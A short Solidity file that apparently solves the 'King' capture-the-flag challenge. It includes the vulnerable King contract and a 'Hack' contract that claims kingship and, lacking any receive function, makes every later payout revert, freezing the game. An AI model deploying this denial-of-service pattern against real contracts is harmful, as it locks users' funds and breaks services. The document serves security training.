// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// Hack
contract KingHack {
    address public king;

    constructor(address payable target) payable {
        uint256 prize = King(target).prize();
        (bool ok, ) = target.call{value: prize}("");
        require(ok, "call failed");
    }

}

// Whoever sends it an amount of ether that is larger than the current prize becomes the new king.

contract King {
    address king;
    uint256 public prize;
    address public owner;

    constructor() payable {
        owner = msg.sender;
        king = msg.sender;
        prize = msg.value;
    }

    receive() external payable {
        require(msg.value >= prize || msg.sender == owner);
        payable(king).transfer(msg.value);
        // (bool success, ) = king.call{value: msg.value}("");
        // require(success, "Eth transfer failed");
        king = msg.sender;
        prize = msg.value;
    }

    function _king() public view returns (address) {
        return king;
    }
}